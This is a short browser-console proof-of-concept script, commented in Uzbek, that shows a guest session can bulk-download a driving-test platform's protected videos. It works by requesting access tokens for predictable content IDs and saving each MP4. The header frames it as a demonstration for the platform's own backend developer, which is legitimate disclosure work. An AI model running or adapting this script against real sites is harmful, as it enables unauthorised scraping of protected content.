/* =====================================================================
   ISBOT SKRIPTI — E-Avto Test video zaifligi (brauzer konsoli uchun)

   MAQSAD: backend dasturchiga ko'rsatish. Bu SIZNING platformangiz.
   Boshqa saytda ruxsatsiz ishlatish mumkin emas.

   QANDAY ISHGA TUSHIRISH:
     1. Saytga oddiy kiring (mehmon sifatida ham bo'ladi).
     2. F12 bosing -> "Console" bo'limiga o'ting.
     3. Shu faylning HAMMASINI nusxalab, konsolga qo'ying va Enter bosing.
     4. Videolar o'z-o'zidan birma-bir "Downloads" papkasiga yuklanadi.

   Dastur hech qanday parol so'ramaydi va hech narsa buzmaydi — faqat
   saytning o'z endpointlariga oddiy foydalanuvchidek murojaat qiladi.
   ===================================================================== */

(async () => {
  const BASE = location.origin;         // shu saytning manzili
  const TICKET = 1;                     // qaysi bilet
  const COUNT = 20;                     // nechta savol
  const sleep = ms => new Promise(r => setTimeout(r, ms));

  console.log('%c[test] Boshlandi — mehmon sessiyasi ishlatilyapti', 'color:#e8a');

  // Brauzer avtomatik token/sessiyani ishlatadi (credentials: include).
  // Hech qanday login kerak emas — siz allaqachon kirgan holatdasiz.
  let total = 0;

  for (let n = 1; n <= COUNT; n++) {
    try {
      // 1) Server videoga ruxsat beradi — ID oldindan ma'lum (1_1, 1_2, ...)
      const a = await fetch(`${BASE}/api/content/hls/${TICKET}_${n}/access`, {
        method: 'POST',
        headers: { 'X-Requested-With': 'XMLHttpRequest' },
        credentials: 'include',
      });
      if (!a.ok) { console.warn(`[${n}] access xato: ${a.status}`); continue; }
      const { url } = await a.json();

      // 2) Oddiy MP4 fayl — butunligicha bitta so'rovda olinadi
      const r = await fetch(BASE + url, { credentials: 'include' });
      if (!r.ok) { console.warn(`[${n}] mp4 xato: ${r.status}`); continue; }
      const blob = await r.blob();
      total += blob.size;

      // 3) Diskka saqlash
      const link = document.createElement('a');
      link.href = URL.createObjectURL(blob);
      link.download = `bilet${TICKET}_savol${String(n).padStart(2, '0')}.mp4`;
      document.body.appendChild(link);
      link.click();
      link.remove();

      console.log(`%c[${n}/${COUNT}] ${link.download} — ${(blob.size/1048576).toFixed(1)} MB`, 'color:#6c6');
      await sleep(900);   // brauzer navbat bilan saqlashi uchun
    } catch (e) {
      console.warn(`[${n}] XATO:`, e.message);
    }
  }

  console.log(`%c[test] Tugadi. Jami ${(total/1048576).toFixed(1)} MB — hammasi parolsiz, 2 daqiqada.`, 'color:#e8a;font-weight:bold');
})();
